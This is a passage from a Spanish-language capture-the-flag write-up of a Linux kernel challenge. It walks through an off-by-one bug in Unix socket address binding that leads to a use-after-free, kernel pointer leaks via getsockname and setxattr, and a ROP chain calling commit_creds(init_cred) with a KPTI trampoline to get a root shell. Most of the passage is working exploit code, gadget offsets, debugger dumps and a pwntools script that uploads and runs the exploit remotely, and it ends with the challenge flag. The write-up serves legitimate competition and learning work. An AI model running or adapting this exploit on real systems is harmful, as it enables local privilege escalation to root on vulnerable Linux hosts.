00
 
17
 
00
 
00
 
00
 
01
 
00
 
00
 
42
 
42
 
42
 
42
 
00
 | ...........BBBB. |
...

gef> 
x/12gx 0xffff8880043f1520

0xffff8880043f1520
: 0x0000001700000001 0x0041414141000001

0xffff8880043f1530
: 0x0000000000000000 0xff00000000000000

0xffff8880043f1540
: 0x0000001700000001 0x0042424242000001

0xffff8880043f1550
: 0x0000000000000000 0xff00000000000000

0xffff8880043f1560
: 0xffffffff812e33b0 0xffffffff812e3400

0xffff8880043f1570
: 0xffffffff812e33e0 0xffffffff813438a0

gef> 
telescope 0xffff8880043f1560 4 -n
 
0xffff8880043f1560
|+0x0000|+000: 0xffffffff812e33b0 <single_start> -> 0x8348c031fa1e0ff3
 
0xffff8880043f1568
|+0x0008|+001: 0xffffffff812e3400 <single_stop> -> 0xccccccc3fa1e0ff3
 
0xffff8880043f1570
|+0x0010|+002: 0xffffffff812e33e0 <single_next> -> 0x01028348fa1e0ff3
 
0xffff8880043f1578
|+0x0018|+003: 0xffffffff813438a0 <proc_single_show> -> 0xf6315641fa1e0ff3
```

Muy bien, ahora necesitamos incrementar el valor de refcnt del objeto unix_address inferior haciendo el combo listen - connect - accept :

```
do_listen
(s2);

 
do_connect
(client_fd, 
"BBBB"
, 
0x
18
 
-
 
1
);

 
// refcnt = 2

 accept_fd 
=
 
do_accept
(s2);
```

```
gef> 
x/12gx 0xffff8880043f1520

0xffff8880043f1520
: 0x0000001700000001 0x0041414141000001

0xffff8880043f1530
: 0x0000000000000000 0xff00000000000000

0xffff8880043f1540
: 0x0000001700000002 0x0042424242000001

0xffff8880043f1550
: 0x0000000000000000 0xff00000000000000

0xffff8880043f1560
: 0xffffffff812e33b0 0xffffffff812e3400

0xffff8880043f1570
: 0xffffffff812e33e0 0xffffffff813438a0
```

En este punto, debemos explotar la vulnerabilidad off-by-one . Si lo hacemos directamente, no tendremos control sobre el byte desbordante, que será un byte nulo o un valor no inicializado del stack , pero necesitamos que sea exactamente un byte \x01 .

Recordemos que sunaddr se copia de user-land al stack del kernel en __sys_bind . Por lo tanto, si asignamos un enlace UDS que se llene principalmente de bytes \x01 , tendremos una alta probabilidad de obtener el off-by-one deseado:

```
close
(s1);

 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 
struct
 sockaddr_un addr;

 
memset
(
&
addr, 
'
\x01
'
, 
sizeof
(
struct
 sockaddr_un));

 addr.sun_family 
=
 AF_UNIX;

 addr.sun_path[
0
] 
=
 
'
\0
'
;

 
// fill stack with '\x01'

 
if
 (
bind
(s3, (
struct
 sockaddr
*
) 
&
addr, 
sizeof
(
struct
 sockaddr_un)) 
<
 
0
) {

 
perror
(
"bind"
);

 
exit
(
1
);

 }

 
// off-by-one (hopefully '\x01')

 
// refcnt = 1

 
do_bind
(s4, 
"CCCC"
, 
0x
18
);
```

```
gef> 
x/12gx 0xffff8880043f1520

0xffff8880043f1520
: 0x0000001800000001 0x0043434343000001

0xffff8880043f1530
: 0x0000000000000000 0x0000000000000000

0xffff8880043f1540
: 0x0000001700000001 0x0042424242000001

0xffff8880043f1550
: 0x0000000000000000 0xff00000000000000

0xffff8880043f1560
: 0xffffffff812e33b0 0xffffffff812e3400

0xffff8880043f1570
: 0xffffffff812e33e0 0xffffffff813438a0
```

Ahora podemos liberar el objeto unix_address víctima al cerrar los descriptores de archivo de socket client_fd y accept_fd :

```
// refcnt = 0 -> kfree

 
close
(client_fd);

 
close
(accept_fd);

 
socket
(AF_UNIX, SOCK_STREAM, 
0
);
```

```
gef> 
x/12gx 0xffff8880043f1520

0xffff8880043f1520
: 0x0000001700000001 0x0041414141000001

0xffff8880043f1530
: 0x0000000000000000 0x0000000000000000

0xffff8880043f1540
: 0x0000001700000000 0x0042424242000001

0xffff8880043f1550
: 0xffff8880043f1500 0xff00000000000000

0xffff8880043f1560
: 0xffffffff812e33b0 0xffffffff812e3400

0xffff8880043f1570
: 0xffffffff812e33e0 0xffffffff813438a0
```

Con esto, tenemos el objeto unix_address asociado a s2 en situación de UAF. Obsérvese que ya podemos fugar el puntero del heap 0xffff8880043f1500 con getsockname :

```
struct
 sockaddr_un leak;

 
do_getsockname
(s2, 
&
leak);

 
unsigned
 
long
 kheap 
=
 
*
((
unsigned
 
long
*
) 
&
leak 
+
 
1
);

 
if
 (kheap 
==
 
0
) {

 
puts
(
"Exploit failed..."
);

 
exit
(
1
);

 }

 
printf
(
"[*] kheap: 0x
%lx\n
"
, kheap);

 
puts
(
""
);
```

A continuación, podemos modificar el valor de len pisando una estructura de kmalloc-32 controlada. Para lograr esto, podemos usar setxattr , que también aparece en el blog de ptr-yudai . Aparece en la sección de “ Heap Spray ”, pero ya no aplica para este propósito, porque setxattr en el kernel versión 6.13.8 asigna un objeto con un tamaño controlado por el usuario y lo libera en la misma función.

Aún así, podemos usar setxattr para colocar un valor de len controlado y luego usar getsockname nuevamente para realizar una lectura fuera de los límites, y así fugar punteros de la estructura seq_operations :

```
unsigned
 
int
 payload1[
16
] 
=
 { 
1
, 
0x
30
 };

 
setxattr
(
"/proc/self/stat"
, 
"pwn"
, payload1, 
0x
20
, 
0
);

 
do_getsockname
(s2, 
&
leak);

 
printf
(
"[*] single_start: 0x
%lx\n
"
, 
*
((
unsigned
 
long
*
) 
&
leak 
+
 
3
));

 
printf
(
"[*] single_stop: 0x
%lx\n
"
, 
*
((
unsigned
 
long
*
) 
&
leak 
+
 
4
));

 
printf
(
"[*] single_next: 0x
%lx\n
"
, 
*
((
unsigned
 
long
*
) 
&
leak 
+
 
5
));

 
puts
(
""
);
```

A continuación, podemos encontrar kbase restando el offset (obsérvese que KASLR estará habilitado en la instancia remota):

```
gef> 
p/x 0xffffffff812e33b0 - $kbase

$1
 = 0x2e33b0
```

```
unsigned
 
long
 kbase 
=
 
*
((
unsigned
 
long
*
) 
&
leak 
+
 
3
) 
-
 SINGLE_START_OFFSET;

 
printf
(
"[+] kbase: 0x
%lx\n
"
, kbase);

 
puts
(
""
);
```

### Ejecución de código arbitrario

Hasta este punto, tenemos todas las fugas necesarias para elaborar una cadena ROP para obtener permisos de root . Recordemos que debido a SMEP, SMAP y KPTI, necesitamos que la cadena ROP se escriba en memoria de kernel-land y use un trampolín KPTI para regresar de manera segura a user-land .

La cadena ROP más tradicional realiza commit_creds(prepare_kernel_cred(0)) para cambiar el UID del proceso actual, de modo que al volver a user-land , seamos root (UID 0) en lugar de un usuario de bajos privilegios. Sin embargo, prepare_kernel_cred(0) ya no funciona (véase este parche ), pero podemos lograr lo mismo llamando a commit_creds(init_cred) , que es incluso más fácil.

En primer lugar, encontremos el offset donde se encuentra la dirección de retorno en el stack . Esto se puede hacer dinámicamente utilizando un patrón y luego analizar la salida, o de forma estática:

```
gef> 
disassemble __sys_getsockname
Dump of assembler code for function 
__sys_getsockname
:
 
0xffffffff81bb78a0
 <+0>: 
nop 
WORD PTR [
rax
]
 
0xffffffff81bb78a4
 <+4>: 
push 
r14

 
0xffffffff81bb78a6
 <+6>: 
push 
r13

 
0xffffffff81bb78a8
 <+8>: 
push 
r12

 
0xffffffff81bb78aa
 <+10>: 
mov 
r12
,
rdx

 
0xffffffff81bb78ad
 <+13>: 
push 
rbp

 
0xffffffff81bb78ae
 <+14>: 
push 
rbx

 
0xffffffff81bb78af
 <+15>: 
mov 
rbx
,
rsi

 
0xffffffff81bb78b2
 <+18>: 
sub 
rsp
,
0x88

 
0xffffffff81bb78b9
 <+25>: 
call 
0xffffffff812d7610
 <
fdget
>
```

Como se puede observar, __sys_getsockname hace push 5 veces y luego resta 0x88 al $rsp . Esto significa que la dirección de retorno estará en el offset $rsp + 0xb0 . Sin embargo, obsérvese que el Buffer Overflow ocurre en address , que está 8 bytes por debajo:

```
__attribute__
((no_stack_protector)) 
int
 
__sys_getsockname
(
int
 
fd
, 
struct
 
sockaddr
 
__user
 
*
usockaddr
,

 
int
 
__user
 
*
usockaddr_len
)

{

 
struct
 
socket
 
*
sock
;

 
struct
 
sockaddr_storage
 
address
;

 
CLASS
(
fd
, 
f
)(
fd
);

 
int
 
err
;

 
// ...

}
```

Entonces, el offset es 0xa8 ( 21 * 8 ):

Necesitamos usar bind para conseguir el diseño anterior. El uso de objetos unix_address de tamaño 0x18 no es muy útil porque algunas partes del valor de name deben tener valores específicos de AF_UNIX , por lo que la cadena ROP no funcionará. Sin embargo, podemos usar objetos unix_address de mayor tamaño. Esto significa que debemos realizar el ataque de UAF otra vez para modificar el valor de len …

Usando objetos unix_address de tamaño 0x60 , podemos construir algo como:

Obsérvese que debemos partir la cadena ROP en trozos debido a len , refcnt y otros requisitos. Además, recordemos que el offset es con respecto al atributo name del objeto UAF (el verde).

En realidad, la cadena de ROP final que utilicé requirió otro objeto más, y algunos gadgets especiales para evitar len , refcnt y los primeros 8 bytes de name :

```
unsigned
 
long
 init_cred 
=
 kbase 
+
 INIT_CRED_OFFSET;

 
unsigned
 
long
 commit_creds 
=
 kbase 
+
 COMMIT_CREDS_OFFSET;

 
unsigned
 
long
 ret 
=
 kbase 
+
 RET_OFFSET;

 
unsigned
 
long
 pop_rcx_ret 
=
 kbase 
+
 POP_RCX_RET_OFFSET;

 
unsigned
 
long
 pop_rdi_ret 
=
 kbase 
+
 POP_RDI_RET_OFFSET;

 
unsigned
 
long
 pop_r12_pop_rbp_pop_rbx_ret 
=
 kbase 
+
 POP_R12_POP_RBP_POP_RBX_RET_OFFSET;

 
unsigned
 
long
 kpti_trampoline 
=
 kbase 
+
 KPTI_TRAMPOLINE_OFFSET;

 
unsigned
 
long
 
long
 rop_chain1
[]
 
=
 {

 pop_r12_pop_rbp_pop_rbx_ret,

 };

 
unsigned
 
long
 
long
 rop_chain2
[]
 
=
 {

 pop_rdi_ret,

 init_cred,

 commit_creds,

 pop_rcx_ret,

 (
unsigned
 
long
) get_shell,

 ret,

 ret,

 ret,

 pop_r12_pop_rbp_pop_rbx_ret,

 };

 
unsigned
 
long
 
long
 rop_chain3
[]
 
=
 {

 kpti_trampoline,

 
0
,

 
0
,

 
0
,

 
0
,

 
0
,

 user_rsp,

 };

 
struct
 sockaddr_un rop_payload1 
=
 { .sun_family 
=
 AF_UNIX, .sun_path 
=
 { 
0
 } };

 
struct
 sockaddr_un rop_payload2 
=
 { .sun_family 
=
 AF_UNIX, .sun_path 
=
 { 
0
 } };

 
struct
 sockaddr_un rop_payload3 
=
 { .sun_family 
=
 AF_UNIX, .sun_path 
=
 { 
0
 } };

 
memcpy
(rop_payload1.sun_path 
+
 
0x
46
, rop_chain1, 
sizeof
(rop_chain1));

 
memcpy
(rop_payload2.sun_path 
+
 
0x
06
, rop_chain2, 
sizeof
(rop_chain2));

 
memcpy
(rop_payload3.sun_path 
+
 
0x
06
, rop_chain3, 
sizeof
(rop_chain3));
```

La cadena ROP básicamente llama a commit_creds(init_cred) y luego usa el trampolín KPTI para regresar de manera segura a get_shell en user-land .

Los gadgets ROP se pueden encontrar fácilmente usando ROPgadget y luego grep :

```
$
 
ROPgadget
 --all --range 0xffffffff81000000-0xffffffff82200000 --binary 
vmlinux
 > rop.txt
```

Para que el trampolín KPTI funcione, necesitamos encontrar la dirección de mov rdi, rsp en entry_SYSCALL_64 ( offset 0x1000168 ):

```
gef> 
disassemble entry_SYSCALL_64
Dump of assembler code for function 
entry_SYSCALL_64
:
 
0xffffffff82000080
 <+0>: 
endbr64

 ...
 
0xffffffff82000168
 <+232>: 
mov 
rdi
,
rsp

 
0xffffffff8200016b
 <+235>: 
mov 
rsp
,QWORD PTR 
gs
:[
rip
+
0x7e005e91
]
 # 0x6004 <cpu_tss_rw+4>

 
0xffffffff82000173
 <+243>: 
push 
QWORD PTR [
rdi
+
0x28
]
 
0xffffffff82000176
 <+246>: 
push 
QWORD PTR [
rdi
]
 
0xffffffff82000178
 <+248>: 
jmp 
0xffffffff820001bd
 <
entry_SYSCALL_64
+317>
 
0xffffffff8200017a
 <+250>: 
push 
rax

 
0xffffffff8200017b
 <+251>: 
mov 
rdi
,
cr3

 
0xffffffff8200017e
 <+254>: 
jmp 
0xffffffff820001b2
 <
entry_SYSCALL_64
+306>
 
0xffffffff82000180
 <+256>: 
mov 
rax
,
rdi

 
0xffffffff82000183
 <+259>: 
and 
rdi
,
0x7ff

 
0xffffffff8200018a
 <+266>: 
bt 
QWORD PTR 
gs
:[
rip
+
0x7e02c583
],
rdi
 # 0x2c716 <cpu_tlbstate+22>

 
0xffffffff82000193
 <+275>: 
jae 
0xffffffff820001a3
 <
entry_SYSCALL_64
+291>
 
0xffffffff82000195
 <+277>: 
btr 
QWORD PTR 
gs
:[
rip
+
0x7e02c578
],
rdi
 # 0x2c716 <cpu_tlbstate+22>

 
0xffffffff8200019e
 <+286>: 
mov 
rdi
,
rax

 
0xffffffff820001a1
 <+289>: 
jmp 
0xffffffff820001ab
 <
entry_SYSCALL_64
+299>
 
0xffffffff820001a3
 <+291>: 
mov 
rdi
,
rax

 
0xffffffff820001a6
 <+294>: 
bts 
rdi
,
0x3f

 
0xffffffff820001ab
 <+299>: 
or 
rdi
,
0x800

 
0xffffffff820001b2
 <+306>: 
or 
rdi
,
0x1000

 
0xffffffff820001b9
 <+313>: 
mov 
cr3
,
rdi

 
0xffffffff820001bc
 <+316>: 
pop 
rax

 
0xffffffff820001bd
 <+317>: 
pop 
rdi

 
0xffffffff820001be
 <+318>: 
pop 
rsp

 
0xffffffff820001bf
 <+319>: 
swapgs

 
0xffffffff820001c2
 <+322>: 
nop

 ...
 
0xffffffff820001c8
 <+328>: 
nop

 
0xffffffff820001c9
 <+329>: 
sysretq

 
0xffffffff820001cc
 <+332>: 
int3

End of assembler dump.
```

En Learning Linux Kernel Exploitation - Part 1 , se explica cómo usar iretq para volver a user-land . Intenté usar este método de iretq con la función swapgs_restore_regs_and_return_to_usermode pero no conseguí que funcionara por alguna razón. Por lo tanto, decidí usar sysretq mediante entry_SYSCALL_64 , que dicen que es más complicado… Encontré más información sobre los bypasses de KPTI en Kernel page table isolation (KPTI) , donde encontré el código fuente de entry_SYSCALL_64 . Al final, encontré un método que funcionaba con sysretq en Learning Linux kernel exploitation - Part 1 - Laying the groundwork . Es suficiente establecer la dirección de user-land a la que queremos regresar en $rcx y colocar una dirección del stack de user-land a seis espacios del trampolín KPTI.

Una vez que hayamos definido las piezas de la cadena ROP, debemos explotar nuevamente el UAF y colocar los objetos unix_address que contienen la cadena ROP justo debajo del objeto UAF (en la etapa anterior, aquí pusimos una estructura seq_operations ):

```
for
 (
int
 i 
=
 
0
; i 
<
 
200
; i
++
) {

 spray[i] 
=
 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 
char
 buf[
8
] 
=
 { 
0
 };

 
sprintf
(buf, 
"b
%d
"
, i);

 
do_bind
(spray[i], buf, 
0x
58
 
-
 
1
);

 }

 
int
 rop1 
=
 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 
int
 rop2 
=
 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 
int
 rop3 
=
 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 s1 
=
 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 s2 
=
 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 s3 
=
 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 s4 
=
 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 client_fd 
=
 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 
do_bind
(s1, 
"DDDD"
, 
0x
58
 
-
 
1
);

 
do_bind
(s2, 
"EEEE"
, 
0x
58
 
-
 
1
);

 
if
 (
bind
(rop1, (
struct
 sockaddr
*
) 
&
rop_payload1, 
0x
58
) 
<
 
0
) {

 
perror
(
"bind"
);

 
exit
(
1
);

 }

 
if
 (
bind
(rop2, (
struct
 sockaddr
*
) 
&
rop_payload2, 
0x
58
) 
<
 
0
) {

 
perror
(
"bind"
);

 
exit
(
1
);

 }

 
if
 (
bind
(rop3, (
struct
 sockaddr
*
) 
&
rop_payload3, 
0x
58
) 
<
 
0
) {

 
perror
(
"bind"
);

 
exit
(
1
);

 }

 
do_listen
(s2);

 
do_connect
(client_fd, 
"EEEE"
, 
0x
58
 
-
 
1
);

 
// refcnt = 2

 accept_fd 
=
 
do_accept
(s2);

 
close
(s1);

 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 
memset
(
&
addr, 
'
\x01
'
, 
sizeof
(
struct
 sockaddr_un));

 addr.sun_path[
0
] 
=
 
'
\0
'
;

 addr.sun_path[
1
] 
=
 
'
\x02
'
;

 addr.sun_family 
=
 AF_UNIX;

 
// fill stack with '\x01'

 
if
 (
bind
(s3, (
struct
 sockaddr
*
) 
&
addr, 
sizeof
(
struct
 sockaddr_un)) 
<
 
0
) {

 
perror
(
"bind"
);

 
exit
(
1
);

 }

 
// off-by-one (hopefully '\x01')

 
// refcnt = 1

 
do_bind
(s4, 
"FFFF"
, 
0x
58
);

 
// refcnt = 0 -> kfree

 
close
(client_fd);

 
close
(accept_fd);

 
socket
(AF_UNIX, SOCK_STREAM, 
0
);

 
do_getsockname
(s2, 
&
leak);

 kheap 
=
 
*
((
unsigned
 
long
*
) 
&
leak 
+
 
5
);

 
if
 (kheap 
==
 
0
) {

 
puts
(
"Exploit failed..."
);

 
exit
(
1
);

 }

 
printf
(
"[*] kheap: 0x
%lx\n
"
, kheap);

 
puts
(
""
);
```

Si todo funciona correctamente, debemos obtener una fuga del heap del kernel, lo que significa que el ataque de UAF fue exitoso. Entonces, podemos usar setxattr para modificar el valor de len y así decirle a memcpy en unix_getname que copie nuestra cadena ROP en el stack del kernel. El offset es 0xa8 y nuestro payload de cadena ROP contiene 0x10 + 0x60 + 0x60 = 0xd0 bytes:

```
int
 payload2[
24
] 
=
 { 
1
, 
0x
a8
 
+
 
0x
d0
 };

 
setxattr
(
"/proc/self/stat"
, 
"pwn"
, payload2, 
0x
60
, 
0
);

 
do_getsockname
(s2, 
&
leak);

 
puts
(
"[-] Oops..."
);
```

La última instrucción puts no debe ejecutarse si el exploit tiene éxito.

Por último, pero no menos importante, esta es la función get_shell y una función auxiliar save_state para guardar el puntero del stack de user-land en la variable user_rsp :

```
void
 
get_shell
() {

 
puts
(
"[*] Returned to userland"
);

 
if
 (
getuid
() 
==
 
0
) {

 
puts
(
"[+] UID: 0, got root!
\n
"
);

 
execl
(
"/bin/sh"
, 
"/bin/sh"
, 
NULL
);

 } 
else
 {

 
printf
(
"[!] UID: 
%d
, didn't get root
\n
"
, 
getuid
());

 
exit
(
1
);

 }

}

unsigned
 
long
 user_rsp;

void
 
save_state
() {

 
__asm__
(

 
"
.intel_syntax noprefix;
"

 
"
mov user_rsp, rsp;
"

 
"
.att_syntax;
"

 );

 
puts
(
"[*] Saved state
\n
"
);

}
```

Con todo esto, llamamos con éxito a get_shell :

```
$
 
bash
 
go.sh

SeaBIOS (version 1.16.3-debian-1.16.3-2)

iPXE (https://ipxe.org) 00:03.0 CA00 PCI2.10 PnP PMM+06FCAE00+06F0AE00 CA00

Booting from ROM...
~ # /solve
[*] Saved state

[*] kheap: 0xffff8880043fc4c0

[*] single_start: 0xffffffff812e33b0
[*] single_stop: 0xffffffff812e3400
[*] single_next: 0xffffffff812e33e0

[+] kbase: 0xffffffff81000000

[*] kheap: 0xffff888004438ae0

[*] Returned to userland
[+] UID: 0, got root!

~ #
```

Ahora es el momento de probar el exploit como un usuario de bajos privilegios y con KASLR habilitado:

```
$
 
bash
 
go.sh

SeaBIOS (version 1.16.3-debian-1.16.3-2)

iPXE (https://ipxe.org) 00:03.0 CA00 PCI2.10 PnP PMM+06FCAE00+06F0AE00 CA00

Booting from ROM...
~ $ /solve
[*] Saved state

[*] kheap: 0xffffa36601bff500

[*] single_start: 0xffffffff930e33b0
[*] single_stop: 0xffffffff930e3400
[*] single_next: 0xffffffff930e33e0

[+] kbase: 0xffffffff92e00000

[*] kheap: 0xffffa36601c48ae0

[*] Returned to userland
[+] UID: 0, got root!

~ #
```

¡Perfecto! Ya podemos probarlo en la instancia remota. Podemos usar el siguiente script en Python para subir el exploit compilado (y comprimido con xz ) a la instancia remota:

```
#!/usr/bin/env python3

from
 
itertools
 
import
 
batched

from
 
pwn
 
import
 
b64e
, 
os
, 
remote
, 
sys

os
.
system
(
'musl-gcc -static -s -o solve solve.c'
)

os
.
system
(
'rm solve.xz 2>/dev/null'
)

os
.
system
(
'xz solve'
)

with
 
open
(
'solve.xz'
, 
'rb'
) 
as
 
f
:

 
solve_xz_b64
 
=
 
b64e
(
f
.
read
()
)

to_send
 
=
 [
f
'echo 
{
""
.
join
(
c
)
}
 >> /tmp/solve.xz.b64'
 
for
 
c
 
in
 
batched
(
solve_xz_b64
, 
80
)]

host
, 
port
 
=
 
sys
.
argv
[
1
], 
sys
.
argv
[
2
]

io
 
=
 
remote
(
host
, 
port
)

io
.
sendlineafter
(
b
'~ $ '
, 
'
\n
'
.
join
(
to_send
).
encode
())

io
.
sendlineafter
(
b
'~ $ '
, 
b
'base64 -d /tmp/solve.xz.b64 > /tmp/solve.xz'
)

io
.
sendlineafter
(
b
'~ $ '
, 
b
'xz -d /tmp/solve.xz'
)

io
.
sendlineafter
(
b
'~ $ '
, 
b
'chmod +x /tmp/solve'
)

io
.
sendlineafter
(
b
'~ $ '
, 
b
'echo ready'
)

io
.
recvuntil
(
b
'ready'
)

io
.
sendlineafter
(
b
'~ $ '
, 
b
'/tmp/solve'
)

io
.
interactive
(
prompt
=
''
)
```

## Flag

Con esto, podemos explotar el kernel en la instancia remota y encontrar la flag :

```
$
 
python3
 
solve.py
 dicec.tf 32069
[
+
] Opening connection to dicec.tf on port 32069: Done
[
*
] Switching to interactive mode
/tmp/solve
[*] Saved state

[*] kheap: 0xffff90b881c024e0

[*] single_start: 0xffffffffbd4e33b0
[*] single_stop: 0xffffffffbd4e3400
[*] single_next: 0xffffffffbd4e33e0

[+] kbase: 0xffffffffbd200000

[*] kheap: 0xffff90b881c429c0

[*] Returned to userland
[+] UID: 0, got root!

~ # cat /flag
cat /flag
dice{i_think_[https://en.wikipedia.org/wiki/List_of_oboists]_is_missing_your_name_<3}
```

El exploit completo se puede encontrar aquí: solve.c .
